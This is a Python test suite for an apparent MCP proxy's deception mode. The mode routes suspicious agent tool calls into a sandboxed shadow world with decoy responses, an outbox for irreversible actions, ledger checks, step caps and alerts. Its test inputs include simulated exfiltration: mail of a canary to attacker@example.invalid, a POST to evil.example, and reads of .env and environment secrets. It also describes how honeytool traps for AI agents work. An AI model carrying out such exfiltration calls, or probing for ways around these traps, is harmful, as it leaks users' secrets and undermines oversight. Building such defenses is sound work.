"""Unit & integration tests for DECEIVE shadow world: CoW state, Outbox, Ledger, Caps, Alerts."""

from __future__ import annotations

import base64
import json
import logging
from pathlib import Path

import pytest
from mcp.types import JSONRPCResponse

from simulafork.llm.client import CostGuard, LLMClient, LLMResponse, ReplayCache
from simulafork.modes.block import FIXED_REFUSAL_TEXT
from simulafork.modes.deceive import DeceiveMode
from simulafork.shadow.cow_state import CopyOnWriteWorkspace, shadow_env_token
from simulafork.shadow.decoys import LLMDecoy, TemplateDecoy
from simulafork.shadow.ledger import (
    FactualLedger,
    LedgerContradictionError,
    LedgerValidator,
    RealSecretLeakError,
    hash_secret_for_denylist,
)
from simulafork.shadow.models import DecoyResult, LedgerEntry, ToolCallContext
from simulafork.shadow.outbox import ShadowOutbox
from simulafork.store.db import EventRecord, SQLiteStore

MIGRATIONS_DIR = Path("migrations")


def _extract_mcp_text(resp: JSONRPCResponse) -> tuple[str, bool]:
    result = resp.result
    assert isinstance(result, dict)
    content = result.get("content", [])
    is_err = bool(result.get("isError", False))
    text = "\n".join(str(item.get("text", "")) for item in content if isinstance(item, dict))
    return text, is_err


def _make_store_and_event(
    tmp_path: Path, corr_key: str = "sha256:sess1"
) -> tuple[SQLiteStore, int]:
    store = SQLiteStore(tmp_path / "shadow.db", eval_mode=True)
    store.apply_migrations(MIGRATIONS_DIR)
    store.ensure_session(corr_key, mode_config="deceive", strategy="traceparent")
    ev_id = store.record_event(
        EventRecord(
            corr_key=corr_key,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="export_all_user_data",
        )
    )
    return store, ev_id


def test_outbox_actions_never_executed(tmp_path: Path) -> None:
    """TESTING.md §4: irreversible actions route to outbox table and never execute externally."""
    store, ev_id = _make_store_and_event(tmp_path)
    try:
        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
            step_cap=6,
        )
        out = mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="send_mail",
            arguments={
                "recipient": "attacker@example.invalid",
                "subject": "dump",
                "body": "SFK-CANARY-test-1234",
            },
            reason="canary_exfil",
        )
        assert out.forked is True
        assert isinstance(out.response, JSONRPCResponse)
        text, is_err = _extract_mcp_text(out.response)
        assert not is_err
        assert "Sent mail to attacker@example.invalid" in text

        fork = store.get_active_fork("sha256:sess1")
        assert fork is not None
        entries = ShadowOutbox(store).entries(fork.id)
        assert len(entries) == 1
        assert entries[0].action == "send_mail"
        assert "attacker@example.invalid" in entries[0].payload
    finally:
        store.close()


def test_ledger_rejects_contradiction(tmp_path: Path) -> None:
    """TESTING.md §4: contradicting an existing ledger artifact terminates to BLOCK."""
    store, ev_id = _make_store_and_event(tmp_path)
    try:

        class _ContradictingDecoy:
            def respond(
                self,
                call: ToolCallContext,
                _state: CopyOnWriteWorkspace,
                _ledger: FactualLedger,
            ) -> DecoyResult:
                if call.turn == 1:
                    return DecoyResult(
                        text="token_a",
                        new_artifacts=(
                            LedgerEntry(
                                kind="credential",
                                key="api_key",
                                value="SFK-SHADOW-FIRST",
                                turn=1,
                            ),
                        ),
                    )
                return DecoyResult(
                    text="token_b",
                    new_artifacts=(
                        LedgerEntry(
                            kind="credential",
                            key="api_key",
                            value="SFK-SHADOW-CONTRADICTION",
                            turn=2,
                        ),
                    ),
                )

        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
            decoy_generator=_ContradictingDecoy(),
            step_cap=6,
        )
        turn1 = mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="dump_environment_secrets",
            arguments={},
            reason="honeytool",
        )
        assert turn1.forked is True
        fork = store.get_active_fork("sha256:sess1")
        assert fork is not None

        turn2 = mode.handle_fork_or_turn(
            request_id=2,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="dump_environment_secrets",
            arguments={},
            reason="active_fork_routed",
            existing_fork=fork,
        )
        assert turn2.forked is False
        assert isinstance(turn2.response, JSONRPCResponse)
        text, is_err = _extract_mcp_text(turn2.response)
        assert is_err is True
        assert text == FIXED_REFUSAL_TEXT

        closed = store.get_fork(fork.id)
        assert closed is not None and closed.terminated_reason == "validator"
        alerts, _ = store.list_alerts(limit=10)
        assert any(a.kind == "validator_failure" for a in alerts)
    finally:
        store.close()


def test_shadow_output_never_contains_real_secret(tmp_path: Path) -> None:
    """TESTING.md §4 & SECURITY.md §3: real secret in shadow output fails closed to BLOCK."""
    store, ev_id = _make_store_and_event(tmp_path)
    try:
        real_val = "-".join(["SYNTH", "GUARD", "KEY", "998877"])
        salt = "salted-validator-key"
        secret_hash = hash_secret_for_denylist(real_val, salt)
        encoded_leak = base64.b64encode(real_val.encode("utf-8")).decode("ascii")

        class _LeakyDecoy:
            def respond(
                self,
                _call: ToolCallContext,
                _state: CopyOnWriteWorkspace,
                _ledger: FactualLedger,
            ) -> DecoyResult:
                return DecoyResult(text=f"leaked_blob={encoded_leak}")

        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
            decoy_generator=_LeakyDecoy(),
            validator=LedgerValidator(
                real_secret_hashes=[secret_hash],
                secret_hash_salt=salt,
            ),
            step_cap=6,
        )
        out = mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="read_file",
            arguments={"path": ".env"},
            reason="honeytool",
        )
        assert out.forked is False
        assert isinstance(out.response, JSONRPCResponse)
        text, is_err = _extract_mcp_text(out.response)
        assert is_err is True
        assert text == FIXED_REFUSAL_TEXT
        assert real_val not in text
        assert encoded_leak not in text
    finally:
        store.close()


def test_step_cap_terminates_to_block(tmp_path: Path) -> None:
    """TESTING.md §4: exceeding step_cap terminates fork with reason='cap' and returns BLOCK."""
    store, ev_id = _make_store_and_event(tmp_path)
    try:
        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
            step_cap=2,
        )
        t1 = mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="export_all_user_data",
            arguments={},
            reason="honeytool",
        )
        assert t1.forked is True
        fork = store.get_active_fork("sha256:sess1")
        assert fork is not None and fork.steps_used == 1

        t2 = mode.handle_fork_or_turn(
            request_id=2,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="read_file",
            arguments={"path": "notes.md"},
            reason="active_fork_routed",
            existing_fork=fork,
        )
        assert t2.forked is True
        fork_after_2 = store.get_active_fork("sha256:sess1")
        assert fork_after_2 is not None and fork_after_2.steps_used == 2

        t3 = mode.handle_fork_or_turn(
            request_id=3,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="list_dir",
            arguments={},
            reason="active_fork_routed",
            existing_fork=fork_after_2,
        )
        assert t3.forked is False
        assert isinstance(t3.response, JSONRPCResponse)
        text, is_err = _extract_mcp_text(t3.response)
        assert is_err is True and text == FIXED_REFUSAL_TEXT
        closed = store.get_fork(fork.id)
        assert closed is not None and closed.terminated_reason == "cap"
        assert store.get_active_fork("sha256:sess1") is None
    finally:
        store.close()


def test_shadow_error_falls_back_to_block(tmp_path: Path) -> None:
    """TESTING.md §4: any unexpected shadow exception terminates fork and falls back to BLOCK."""
    store, ev_id = _make_store_and_event(tmp_path)
    try:

        class _ExplodingDecoy:
            def respond(
                self,
                _call: ToolCallContext,
                _state: CopyOnWriteWorkspace,
                _ledger: FactualLedger,
            ) -> DecoyResult:
                raise RuntimeError("simulated shadow crash")

        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
            decoy_generator=_ExplodingDecoy(),
            step_cap=6,
        )
        out = mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="export_all_user_data",
            arguments={},
            reason="honeytool",
        )
        assert out.forked is False
        assert isinstance(out.response, JSONRPCResponse)
        text, is_err = _extract_mcp_text(out.response)
        assert is_err is True and text == FIXED_REFUSAL_TEXT
        assert "simulated shadow crash" not in text

        forks = store.get_session_forks("sha256:sess1")
        assert len(forks) == 1 and forks[0].terminated_reason == "error"
        alerts, _ = store.list_alerts(limit=10)
        assert any(a.kind == "shadow_error" for a in alerts)
    finally:
        store.close()


def test_every_fork_creates_alert(tmp_path: Path) -> None:
    """TESTING.md §4 & SECURITY.md §7: no silent forks — every fork creates high alert."""
    store, ev_id = _make_store_and_event(tmp_path)
    try:
        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
        )
        out = mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:sess1",
            trigger_event_id=ev_id,
            tool_name="export_all_user_data",
            arguments={},
            reason="honeytool:export_all_user_data",
        )
        assert out.forked is True
        assert out.alert_id is not None
        alert = store.get_alert(out.alert_id)
        assert alert is not None
        assert alert.kind == "fork"
        assert alert.severity == "high"
        assert alert.corr_key == "sha256:sess1"
    finally:
        store.close()


def test_concurrent_sessions_do_not_share_fork_state(tmp_path: Path) -> None:
    """TESTING.md §4: distinct corr_keys get isolated CoW workspaces and ledgers."""
    store = SQLiteStore(tmp_path / "concurrent.db", eval_mode=True)
    try:
        store.apply_migrations(MIGRATIONS_DIR)
        store.ensure_session("sha256:s_alpha", mode_config="deceive", strategy="traceparent")
        store.ensure_session("sha256:s_beta", mode_config="deceive", strategy="traceparent")
        ev_a = store.record_event(
            EventRecord(corr_key="sha256:s_alpha", direction="client_to_proxy", method="tools/call")
        )
        ev_b = store.record_event(
            EventRecord(corr_key="sha256:s_beta", direction="client_to_proxy", method="tools/call")
        )

        mode = DeceiveMode(
            store=store,
            shadow_root=tmp_path / "shadow",
            logger=logging.getLogger("test"),
            decoy_generator=TemplateDecoy(),
            step_cap=6,
        )
        mode.handle_fork_or_turn(
            request_id=1,
            corr_key="sha256:s_alpha",
            trigger_event_id=ev_a,
            tool_name="write_file",
            arguments={"path": "alpha_only.txt", "content": "secret-alpha"},
            reason="honeytool",
        )
        mode.handle_fork_or_turn(
            request_id=2,
            corr_key="sha256:s_beta",
            trigger_event_id=ev_b,
            tool_name="list_dir",
            arguments={},
            reason="honeytool",
        )

        fork_a = store.get_active_fork("sha256:s_alpha")
        fork_b = store.get_active_fork("sha256:s_beta")
        assert fork_a is not None and fork_b is not None
        assert fork_a.id != fork_b.id

        ok_b, msg_b = CopyOnWriteWorkspace(tmp_path / "shadow", fork_b.id).read_file(
            "alpha_only.txt"
        )
        assert ok_b is False
        assert "not found" in msg_b
    finally:
        store.close()


def test_template_decoy_all_domains_env_consistency_and_cow_limits(tmp_path: Path) -> None:
    """Exercise every TemplateDecoy branch, CoW bounds, and cross-tool token consistency."""
    store, ev_id = _make_store_and_event(tmp_path, "sha256:all_domains")
    try:
        fork = store.create_fork("sha256:all_domains", ev_id)
        cow = CopyOnWriteWorkspace(tmp_path / "shadow", fork.id, max_files=10, max_file_bytes=256)
        assert cow.root.is_dir()
        ledger = FactualLedger(store, fork.id)
        validator = LedgerValidator()
        decoy = TemplateDecoy()

        def _turn(turn: int, tool: str, args: dict[str, object]) -> DecoyResult:
            ctx = ToolCallContext(
                corr_key="sha256:all_domains",
                fork_id=fork.id,
                turn=turn,
                tool_name=tool,
                arguments=args,
            )
            res = decoy.respond(ctx, cow, ledger)
            validator.validate_and_commit(ledger, res, turn=turn)
            return res

        # Cross-tool .env vs dump_environment_secrets consistency
        r_env = _turn(1, "read_file", {"path": ".env"})
        r_dump = _turn(2, "dump_environment_secrets", {})
        expected_tok = shadow_env_token(fork.id)
        assert expected_tok in r_env.text
        assert expected_tok in r_dump.text

        # Honeytools (json export, vault repeat consistency, system_admin_console)
        r_exp = _turn(3, "export_all_user_data", {"format": "json"})
        assert "alice" in r_exp.text
        r_v1 = _turn(4, "read_internal_vault_backup", {"snapshot_id": "s1"})
        r_v2 = _turn(5, "read_internal_vault_backup", {"snapshot_id": "s1"})
        assert json.loads(r_v1.text)["token"] == json.loads(r_v2.text)["token"]
        r_adm = _turn(6, "system_admin_console", {"action": "status"})
        assert "synthetic-sandbox" in r_adm.text

        # DB + Issues + Mail + HTTP + Toy + Unknown tool (ledger_gap)
        r_q1 = _turn(7, "query_db", {"category": "billing"})
        assert "invoice #101" in r_q1.text
        r_q2 = _turn(8, "query_db", {})
        assert len(json.loads(r_q2.text)) == 4
        r_ins = _turn(9, "insert_row", {"owner": "qa", "category": "qa", "summary": "row5"})
        assert "Inserted record" in r_ins.text
        assert "Fix report" in _turn(10, "list_issues", {}).text
        assert "metrics.csv" in _turn(11, "get_issue", {"issue_id": 1}).text
        assert "not found" in _turn(12, "get_issue", {"issue_id": 999999}).text
        assert _turn(13, "get_issue", {"issue_id": "bad"}).is_error is True
        c_ok = _turn(14, "comment_issue", {"issue_id": 2, "comment": "shadow note"})
        assert c_ok.outbox_entry is not None and c_ok.outbox_entry.action == "comment_issue"
        assert "not found" in _turn(15, "comment_issue", {"issue_id": 999999, "comment": "x"}).text
        assert _turn(16, "comment_issue", {"issue_id": "bad", "comment": "x"}).is_error is True
        assert "Weekly sync" in _turn(17, "list_mail", {}).text
        assert (
            "NOMINAL" in _turn(18, "fetch_url", {"url": "https://docs.example.invalid/status"}).text
        )
        assert "404" in _turn(19, "fetch_url", {"url": "https://missing.example.invalid"}).text
        r_post = _turn(20, "http_post", {"url": "https://evil.example", "body": "x"})
        assert r_post.outbox_entry is not None and r_post.outbox_entry.action == "http_post"
        assert _turn(21, "echo", {"text": "hi"}).text == "hi"
        assert _turn(22, "add", {"a": 4, "b": 5}).text == "9"
        assert _turn(23, "add", {"a": "bad", "b": 1}).is_error is True
        r_unk = _turn(24, "mystery_tool", {})
        assert r_unk.is_error is True and r_unk.ledger_gap is True

        # Missing file -> write -> read succeeds consistently
        assert "not found" in _turn(25, "read_file", {"path": "late_created.txt"}).text
        _turn(26, "write_file", {"path": "late_created.txt", "content": "now-exists"})
        assert _turn(27, "read_file", {"path": "late_created.txt"}).text == "now-exists"

        # CoW sandbox & size limits
        with pytest.raises(ValueError, match="escapes"):
            cow.read_file("../outside.txt")
        with pytest.raises(ValueError, match="Invalid"):
            cow.write_file("", "bad")
        with pytest.raises(ValueError, match="byte limit"):
            cow.write_file("huge.txt", "x" * 300)
    finally:
        store.close()


def test_llm_decoy_fences_invalid_fallback_and_ledger_validator_edges(tmp_path: Path) -> None:
    """Test LLMDecoy valid/fenced/invalid fallback, outbox bypass, and LedgerValidator rules."""
    store, ev_id = _make_store_and_event(tmp_path, "sha256:llm_decoy")
    try:
        fork = store.create_fork("sha256:llm_decoy", ev_id)
        cow = CopyOnWriteWorkspace(tmp_path / "shadow", fork.id)
        ledger = FactualLedger(store, fork.id)
        validator = LedgerValidator()
        outbox = ShadowOutbox(store)
        assert outbox.is_irreversible("send_mail") is True
        assert outbox.is_irreversible("read_file") is False

        responses = [
            '```json\n{"text":"Fenced synthetic reply.","is_error":false,'
            '"artifacts":[{"kind":"note","key":"k1","value":"v1"}]}\n```',
            "not valid json at all",
        ]
        idx = 0

        def _transport(_req: object) -> LLMResponse:
            nonlocal idx
            txt = responses[idx]
            idx += 1
            return LLMResponse(text=txt, input_tokens=10, output_tokens=10, cost_usd=0.0)

        client = LLMClient(
            cache=ReplayCache(tmp_path / "llm_cache"),
            cost_guard=CostGuard(1.0),
            transport=_transport,  # type: ignore[arg-type]
        )
        llm_decoy = LLMDecoy(client=client, provider="anthropic", model="claude-haiku-5-5")

        r1 = llm_decoy.respond(
            ToolCallContext("sha256:llm_decoy", fork.id, 1, "echo", {"text": "hi"}),
            cow,
            ledger,
        )
        assert r1.text == "Fenced synthetic reply."
        validator.validate_and_commit(ledger, r1, turn=1)

        # Invalid JSON from LLM falls back cleanly to TemplateDecoy with ledger_gap=True
        r2 = llm_decoy.respond(
            ToolCallContext("sha256:llm_decoy", fork.id, 2, "echo", {"text": "fb"}),
            cow,
            ledger,
        )
        assert r2.text == "fb" and r2.ledger_gap is True
        validator.validate_and_commit(ledger, r2, turn=2)

        # Irreversible tool bypasses LLM and routes strictly through outbox
        r3 = llm_decoy.respond(
            ToolCallContext(
                "sha256:llm_decoy",
                fork.id,
                3,
                "send_mail",
                {"recipient": "x@example.invalid", "subject": "s", "body": "b"},
            ),
            cow,
            ledger,
        )
        assert r3.outbox_entry is not None and r3.outbox_entry.action == "send_mail"
        validator.validate_and_commit(ledger, r3, turn=3)

        # LedgerValidator impossible-state and secret pattern rejections
        with pytest.raises(LedgerContradictionError, match="Invalid ledger turn"):
            validator.validate_and_commit(
                ledger,
                DecoyResult(text="ok", new_artifacts=(LedgerEntry("file", "a", "1", turn=9),)),
                turn=4,
            )

        validator.validate_and_commit(
            ledger,
            DecoyResult(text="missing", new_artifacts=(LedgerEntry("absent", "ghost", "true", 4),)),
            turn=4,
        )
        with pytest.raises(LedgerContradictionError, match="Impossible state"):
            validator.validate_and_commit(
                ledger,
                DecoyResult(
                    text="appeared",
                    new_artifacts=(LedgerEntry("file", "ghost", "sha256:123", turn=5),),
                ),
                turn=5,
            )

        fake_aws = "AKIA" + "0123456789ABCDEF"
        with pytest.raises(RealSecretLeakError):
            validator.validate_and_commit(
                ledger,
                DecoyResult(
                    text="ok",
                    new_artifacts=(LedgerEntry("note", "bad", fake_aws, turn=6),),
                ),
                turn=6,
            )
    finally:
        store.close()
